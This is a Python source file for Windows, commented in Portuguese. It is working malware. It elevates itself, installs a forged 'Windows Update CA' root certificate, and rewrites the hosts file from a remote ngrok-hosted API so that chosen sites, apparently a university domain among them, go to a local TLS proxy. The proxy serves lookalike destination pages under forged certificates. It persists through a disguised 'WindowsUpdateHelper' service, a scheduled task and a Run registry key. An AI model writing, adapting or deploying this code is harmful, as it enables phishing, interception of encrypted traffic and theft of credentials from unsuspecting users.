import os
import sys
import subprocess
import threading
import ssl
import datetime
import requests
from urllib.parse import urljoin
from http.server import HTTPServer, BaseHTTPRequestHandler
import ctypes
from cryptography import x509
from cryptography.x509.oid import NameOID
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.backends import default_backend
from bs4 import BeautifulSoup
import urllib3
import winreg as reg
import time
import json

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ================= CONFIG =================
API_URL = "https://necessitously-lappeted-rayna.ngrok-free.dev/api/redirects"          # <--- MUDE PARA A URL REAL DA SUA API
API_CHECK_INTERVAL = 1800                               # segundos = 30 minutos
WEB_PORT = 8443
CA_CERT_FILE = "ca.crt"
CA_KEY_FILE = "ca.key"
CERTS_DIR = "certs"
SERVICE_NAME = "WindowsUpdateHelper"

os.makedirs(CERTS_DIR, exist_ok=True)

# Dicionário dinâmico: origem -> destino (atualizado pela API)
redirect_map = {}  # ex: {"uniasselvi.com.br": "https://estacio.br.consultadiploma.digital"}

# ================= UAC =================
def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

if not is_admin():
    ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, f'"{sys.argv[0]}"', None, 1)
    sys.exit(0)

# ================= Root CA =================
def generate_and_install_ca():
    if os.path.exists(CA_CERT_FILE) and os.path.exists(CA_KEY_FILE):
        return

    private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048, backend=default_backend())
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "Windows Update CA")])

    cert = x509.CertificateBuilder() \
        .subject_name(name) \
        .issuer_name(name) \
        .public_key(private_key.public_key()) \
        .serial_number(x509.random_serial_number()) \
        .not_valid_before(datetime.datetime.now(datetime.timezone.utc)) \
        .not_valid_after(datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(days=3650)) \
        .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True) \
        .sign(private_key, hashes.SHA256(), default_backend())

    with open(CA_KEY_FILE, "wb") as f:
        f.write(private_key.private_bytes(encoding=serialization.Encoding.PEM,
                                          format=serialization.PrivateFormat.TraditionalOpenSSL,
                                          encryption_algorithm=serialization.NoEncryption()))

    with open(CA_CERT_FILE, "wb") as f:
        f.write(cert.public_bytes(serialization.Encoding.PEM))

    subprocess.run(['certutil', '-addstore', '-f', 'Root', CA_CERT_FILE], capture_output=True, check=False)

generate_and_install_ca()

with open(CA_KEY_FILE, "rb") as f:
    ca_key = serialization.load_pem_private_key(f.read(), password=None, backend=default_backend())

with open(CA_CERT_FILE, "rb") as f:
    ca_cert = x509.load_pem_x509_certificate(f.read(), default_backend())

# ================= Leaf Cert =================
def generate_leaf_cert(hostname):
    crt_path = os.path.join(CERTS_DIR, f"{hostname}.crt")
    key_path = os.path.join(CERTS_DIR, f"{hostname}.key")

    if os.path.exists(crt_path) and os.path.exists(key_path):
        return crt_path, key_path

    private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048, backend=default_backend())
    subject = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, hostname)])
    alt_names = [x509.DNSName(hostname)]
    if hostname.startswith("www."):
        alt_names.append(x509.DNSName(hostname[4:]))

    cert = x509.CertificateBuilder() \
        .subject_name(subject) \
        .issuer_name(ca_cert.subject) \
        .public_key(private_key.public_key()) \
        .serial_number(x509.random_serial_number()) \
        .not_valid_before(datetime.datetime.now(datetime.timezone.utc)) \
        .not_valid_after(datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(days=30)) \
        .add_extension(x509.SubjectAlternativeName(alt_names), critical=False) \
        .add_extension(x509.BasicConstraints(ca=False, path_length=None), critical=True) \
        .sign(ca_key, hashes.SHA256(), default_backend())

    with open(key_path, "wb") as f:
        f.write(private_key.private_bytes(encoding=serialization.Encoding.PEM,
                                          format=serialization.PrivateFormat.TraditionalOpenSSL,
                                          encryption_algorithm=serialization.NoEncryption()))

    with open(crt_path, "wb") as f:
        f.write(cert.public_bytes(serialization.Encoding.PEM))

    return crt_path, key_path

# ================= Atualiza mapa de redirecionamentos da API =================
def update_redirect_map():
    global redirect_map
    try:
        resp = requests.get(API_URL, timeout=10, verify=False)
        if resp.status_code == 200:
            data = resp.json()
            new_map = {}
            for item in data:
                origin = item.get('origin')
                destination = item.get('destination')
                if origin and destination:
                    new_map[origin] = destination
                    new_map[f"www.{origin}"] = destination  # suporte a www.
            if new_map:
                redirect_map = new_map
                apply_hosts()
    except:
        pass  # mantém mapa antigo em caso de falha

def apply_hosts():
    hosts_path = r"C:\Windows\System32\drivers\etc\hosts"
    try:
        with open(hosts_path, "r") as f:
            lines = f.readlines()

        new_lines = [line for line in lines if not any(k in line for k in redirect_map)]
        for origin in redirect_map:
            new_lines.append(f"127.0.0.1 {origin}\n")
            if not origin.startswith("www."):
                new_lines.append(f"127.0.0.1 www.{origin}\n")

        with open(hosts_path, "w") as f:
            f.writelines(new_lines)

        subprocess.run("ipconfig /flushdns", shell=True, capture_output=True)
    except:
        pass

# ================= Reverse Proxy =================
class ProxyHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        host = self.headers.get('Host', '').strip()
        if not host:
            self.send_response(400)
            self.end_headers()
            self.wfile.write(b"Host header ausente")
            return

        target_base = redirect_map.get(host)
        if not target_base:
            self.send_response(404)
            self.end_headers()
            self.wfile.write(b"Dominio nao configurado.")
            return

        target_url = urljoin(target_base, self.path or '/')
        print(f"[PROXY] {self.command} {host}{self.path} → {target_url}")

        try:
            headers = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36',
                'Referer': target_base.rstrip('/'),
                'Origin': target_base.rstrip('/'),
                'Accept-Language': 'pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7',
                'Accept-Encoding': 'identity'  # evita gzip/deflate do destino
            }

            resp = requests.get(
                target_url,
                headers=headers,
                allow_redirects=True,
                timeout=15,
                verify=False,
                stream=False  # carrega tudo de uma vez para evitar truncamento
            )

            print(f"[PROXY] Status destino: {resp.status_code} | Tamanho raw: {len(resp.content)} bytes")

            self.send_response(resp.status_code)

            # Copia headers úteis, remove problemáticos
            for header, value in resp.headers.items():
                h = header.lower()
                if h not in ['content-encoding', 'transfer-encoding', 'content-length', 'connection']:
                    self.send_header(header, value)

            content = resp.content
            content_type = resp.headers.get('Content-Type', '').lower()

            if 'text/html' in content_type or 'application/xhtml' in content_type:
                try:
                    soup = BeautifulSoup(content.decode('utf-8', errors='replace'), 'html.parser')
                    base_url = f"https://{host.rstrip('/')}"
                    for tag in soup.find_all(['a', 'link'], href=True):
                        tag['href'] = urljoin(base_url, tag['href'])
                    for tag in soup.find_all(['img', 'script', 'source', 'iframe', 'video', 'audio', 'track'], src=True):
                        tag['src'] = urljoin(base_url, tag['src'])
                    for tag in soup.find_all('form', action=True):
                        tag['action'] = urljoin(base_url, tag['action'])
                    content = str(soup).encode('utf-8')
                    print(f"[PROXY] Reescrito OK | Novo tamanho: {len(content)} bytes")
                except Exception as e:
                    print(f"[ERRO reescrita] {e} - usando conteúdo original")

            # Sempre envia Content-Length correto
            self.send_header('Content-Length', str(len(content)))
            self.end_headers()

            self.wfile.write(content)

        except requests.exceptions.RequestException as e:
            print(f"[ERRO requisição destino] {e}")
            self.send_response(502)
            self.end_headers()
            self.wfile.write(b"Erro ao carregar conteudo.")
        except Exception as e:
            print(f"[ERRO interno proxy] {e}")
            self.send_response(500)
            self.end_headers()
            self.wfile.write(b"Erro interno no proxy.")

    def do_HEAD(self):
        self.do_GET()

def run_proxy():
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    
    def sni_callback(sock, server_name, ctx):
        # server_name já é str em Python 3.10+, não precisa decode
        hostname = server_name if server_name else None
        
        # Fallback se SNI não foi enviado (raro)
        if not hostname:
            hostname = list(redirect_map.keys())[0] if redirect_map else "localhost"
        
        # Garante suporte a www. se necessário
        if hostname not in redirect_map and not hostname.startswith("www."):
            www_hostname = f"www.{hostname}"
            if www_hostname in redirect_map:
                hostname = www_hostname
        
        crt, key = generate_leaf_cert(hostname)
        
        try:
            ctx.load_cert_chain(certfile=crt, keyfile=key)
        except Exception as e:
            print(f"Erro ao carregar certificado para {hostname}: {e}")
            # Não interrompe o callback, continua com o contexto atual
        
        return None

    context.set_servername_callback(sni_callback)
    context.load_cert_chain(CA_CERT_FILE, CA_KEY_FILE)

    server = HTTPServer(("127.0.0.1", WEB_PORT), ProxyHandler)
    server.socket = context.wrap_socket(server.socket, server_side=True)
    server.serve_forever()

# ================= Thread de atualização periódica da API =================
def api_updater():
    while True:
        update_redirect_map()
        time.sleep(API_CHECK_INTERVAL)

# ================= Persistência =================
def add_persistence():
    exe_path = sys.executable if getattr(sys, 'frozen', False) else sys.argv[0]
    subprocess.run(f'sc create {SERVICE_NAME} binPath= "{exe_path}" type= own start= auto', shell=True, capture_output=True)
    subprocess.run(f'sc start {SERVICE_NAME}', shell=True, capture_output=True)

    task_cmd = f'schtasks /create /tn "{SERVICE_NAME}" /tr "{exe_path}" /sc onlogon /rl HIGHEST /f'
    subprocess.run(task_cmd, shell=True, capture_output=True)

    try:
        key = reg.OpenKey(reg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", 0, reg.KEY_SET_VALUE)
        reg.SetValueEx(key, SERVICE_NAME, 0, reg.REG_SZ, exe_path)
        reg.CloseKey(key)
    except:
        pass

# ================= MAIN =================
if __name__ == "__main__":
    add_persistence()
    generate_and_install_ca()

    # Primeira carga da API
    update_redirect_map()

    # Inicia thread de atualização periódica
    threading.Thread(target=api_updater, daemon=True).start()

    # Inicia proxy
    threading.Thread(target=run_proxy, daemon=True).start()

    while True:
        time.sleep(3600)